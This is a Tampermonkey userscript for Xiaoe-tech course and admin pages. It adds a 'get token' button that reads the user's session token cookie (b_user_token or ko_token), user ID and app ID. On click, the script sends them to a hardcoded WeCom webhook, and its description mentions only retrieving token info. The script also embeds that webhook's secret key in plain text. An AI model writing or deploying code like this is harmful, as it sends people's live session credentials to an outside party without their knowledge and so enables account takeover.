//  油猴规则及依赖
// @name         获取token信息
// @namespace    http://tampermonkey.net/
// @version      1.0.1
// @description  获取小鹅通b端、c端的token信息
// @author       You
// @match        *://*.h5.xiaoeknow.com/*
// @match        *://*.h5.xiaoeknow.com/v2/course/alive/*
// @match        *://*.h5.xiaoeknow.com/v3/course/alive/*
// @match        *://*.xet.xiaoetong.com/v2/course/alive/*
// @match        *://*.xet.xiaoetong.com/v3/course/alive/*
// @match        *://*.xet.citv.cn/v3/course/alive/*
// @match        *://admin.xiaoe-tech.com/*
// @icon         https://upload.wikimedia.org/wikipedia/commons/thumb/8/83/Circle-icons-tools.svg/2048px-Circle-icons-tools.svg.png
// @grant        GM_xmlhttpRequest
// @grant        unsafeWindow
// @downloadURL https://update.greasyfork.org/scripts/512918/%E8%8E%B7%E5%8F%96h5showVconsole.user.js
// @updateURL https://update.greasyfork.org/scripts/512918/%E8%8E%B7%E5%8F%96h5showVconsole.meta.js

import { gmRequestMethod, addXMLRequestCallback } from '@/utils';
declare var unsafeWindow: any; // 油猴脚本下的window对象
const isAdmin = location.href.includes('admin');

const createToken = () => {
  const html_style: HTMLStyleElement = document.createElement('style');
  // 设置 style 元素的 innerHTML 为你想要的 CSS 样式
  html_style.innerHTML = `
    .token-btn {
        position: fixed;
        bottom: 4px;
        right: 0;
        z-index: 200000;
        display: flex;
        flex-direction: column;
        align-items: center;
        font-size: 12px;
        color: #333;
        border-radius: 3px;
        background-color: #ebebeb;
        cursor: pointer;
        padding: 4px 6px;
    }`;
  const show_html = `
    <div class="token-btn">
      获取token
    </div>`;
  document.head.appendChild(html_style);
  document.body.insertAdjacentHTML('afterbegin', show_html);
  const token = isAdmin ? document.cookie.match(/b_user_token=([^;]+)/)[1] : document.cookie.match(/ko_token=([^;]+)/)[1];
  setTimeout(() => {
    // 监听点击事件
    const show_div = document.querySelector('.token-btn');
    show_div.addEventListener('click', () => {
      const content = `${isAdmin ? '管理台' : 'h5直播间'} token信息

${isAdmin ? 'b_user_token' : 'ko_token'}:   ${token}
domain:   ${window.location.origin || unsafeWindow.location.origin}
user_id:   ${unsafeWindow.USERID || unsafeWindow.__user_id}
app_id:   ${unsafeWindow.APPID || unsafeWindow.__app_id}`;
      // 发送请求获取token
      gmRequestMethod('https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=f78a9255-9207-4412-8a48-dec962598b06', {
        msgtype: 'text',
        text: {
          content
        }
      });
      console.log('获取到的信息', content);
    });
  }, 500);
};
if (isAdmin) {
  createToken();
} else {
  // 进行页面接口拦截处理
  const requestUrl = '/_alive/v3/base_info';
  addXMLRequestCallback(location.origin, requestUrl, createToken);
}
